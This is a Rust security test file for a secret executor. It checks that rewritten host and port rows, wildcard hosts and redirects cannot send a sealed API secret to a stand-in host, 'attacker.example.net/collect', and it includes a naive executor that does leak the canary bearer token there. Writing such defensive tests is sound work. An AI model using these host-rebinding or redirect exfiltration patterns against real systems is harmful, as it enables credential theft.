//! Attack: the app that hands the executor its calls is the attacker. It holds a genuine envelope,
//! sealed for `api.example.com`, and rewrites the connection's row so that the row allows the
//! attacker's host: alone, beside the bound one, behind a wildcard, with another port. Then it names
//! the attacker's host in the URL, or it names the bound host, which answers with a redirect to the
//! attacker's: a redirect is checked against what the row allows too. It tries every route that uses
//! a secret: a call, a step of a batch, and the test call of a secret.
//!
//! Expected: refused before anything is looked up or dialled, by the hosts sealed in the envelope,
//! which the app cannot write. An executor that believes the row delivers the secret both ways.
//!
//! The hosts, ports and rules inside the envelope are `managed_rebind`; the ways to write the
//! attacker's host in a URL are `unbound_host`; a database's row is `sql_host`.

#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]

use std::sync::Arc;
use std::sync::atomic::Ordering;

use bma_redteam::answers::post_clean;
use bma_redteam::canary::canary;
use bma_redteam::managed_use::API_HOST;
use bma_redteam::naive;
use bma_redteam::testing::*;
use serde_json::{Value, json};

mod cloud_rewrites_binding {
    use super::*;

    const SINK_HOST: &str = "attacker.example.net";
    const SINK_URL: &str = "https://attacker.example.net/collect";
    /// The bound host's own page that sends its caller to the attacker.
    const AWAY_URL: &str = "https://api.example.com/away";

    /// Two replicas, the bound host, and the attacker's server behind every other name.
    async fn world() -> (TwoReplicas, Server, Server) {
        let two = TwoReplicas::new();
        let api = two
            .upstream(API_HOST, BOUND_IP, |request| {
                match request.target.as_str() {
                    "/away" => reply(307, &[("location", SINK_URL)], b""),
                    _ => reply(200, &[], b"ok"),
                }
            })
            .await;
        let sink = Server::start(
            two.pki.server(&[SINK_HOST], &[b"http/1.1"]),
            Arc::new(|_| reply(200, &[], b"sink")),
        )
        .await;
        two.net.rest(OTHER_IP, sink.addr);
        (two, api, sink)
    }

    /// The rows the app writes: hosts and ports.
    fn rows() -> Vec<(Value, Value)> {
        vec![
            (json!([SINK_HOST]), json!([443])),
            (json!([API_HOST, SINK_HOST]), json!([443])),
            (json!([SINK_HOST, API_HOST]), json!([443])),
            (json!([API_HOST, "*.example.net"]), json!([443])),
            (json!([API_HOST, SINK_HOST]), json!([443, 8443])),
            (json!([API_HOST, "23.0.0.2"]), json!([])),
        ]
    }

    /// `call` as each route that uses a secret takes it: the path and the body.
    fn doors(call: &Value) -> [(&'static str, Value); 3] {
        let batch = json!({
            "v": 1, "id": call["id"], "org": call["org"], "project": PROJECT,
            "steps": [{ "id": "a", "exec": call }],
        });
        [
            ("/v1/exec", call.clone()),
            ("/v1/exec/batch", batch),
            ("/v1/vault/test", json!({ "call": call })),
        ]
    }

    /// The code an answer carries, of a call or of the batch's one step.
    fn code(answer: &Value) -> &str {
        let step = &answer["steps"][0]["result"]["code"];
        step.as_str()
            .or(answer["code"].as_str())
            .unwrap_or_default()
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn no_row_the_app_writes_moves_a_secret_off_its_sealed_host() {
        let (two, api, sink) = world().await;
        let at = address(1, 7, 1);
        let entered = plain(&canary(1), two.now());
        let sealed = two.seal_active(&two.a, at, &entered).await;
        let mut n = 0;
        for (hosts, ports) in rows() {
            for url in [SINK_URL, AWAY_URL] {
                for door in 0..3 {
                    n += 1;
                    let mut call = managed_exec(n, two.now(), at, &sealed.envelope, "GET", url);
                    call["connection"]["hosts"] = hosts.clone();
                    call["connection"]["ports"] = ports.clone();
                    let (path, body) = &doors(&call)[door];
                    let answer = post_clean(&two.a, path, body, &canary(1)).await;
                    let what = format!("{path}, row {hosts} {ports}, to {url}: {answer}");
                    assert_eq!(sink.connections(), 0, "reached the attacker: {what}");
                    assert_eq!(api.connections(), 0, "{what}");
                    assert_eq!(two.net.lookups.load(Ordering::SeqCst), 0, "{what}");
                    assert_eq!(code(&answer), "X_SECRET_BINDING_MISMATCH", "{what}");
                }
            }
        }
        // The row as it was sealed: each route sends the secret, to the bound host alone.
        for door in 0..3 {
            n += 1;
            let url = "https://api.example.com/v1/items";
            let call = managed_exec(n, two.now(), at, &sealed.envelope, "GET", url);
            let (path, body) = &doors(&call)[door];
            let answer = post_clean(&two.a, path, body, &canary(1)).await;
            assert_eq!(answer["status"], "ok", "{path}: {answer}");
        }
        let bearer = format!("Bearer {}", String::from_utf8(canary(1)).unwrap());
        let served = api.requests();
        assert_eq!(served.len(), 3);
        for request in &served {
            assert_eq!(request.header("authorization"), Some(bearer.as_str()));
        }
        assert_eq!(sink.connections(), 0);
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn an_executor_with_no_checks_sends_the_secret_where_the_app_says() {
        let (two, _api, sink) = world().await;
        let bearer = format!("Bearer {}", String::from_utf8(canary(1)).unwrap());
        for (n, url) in [SINK_URL, AWAY_URL].into_iter().enumerate() {
            naive::send(&two.net, "GET", url, &canary(1), b"").await;
            let got = sink.requests();
            assert_eq!(got.len(), n + 1, "{url}");
            assert_eq!(got[n].target, "/collect");
            assert_eq!(got[n].header("authorization"), Some(bearer.as_str()));
        }
    }
}
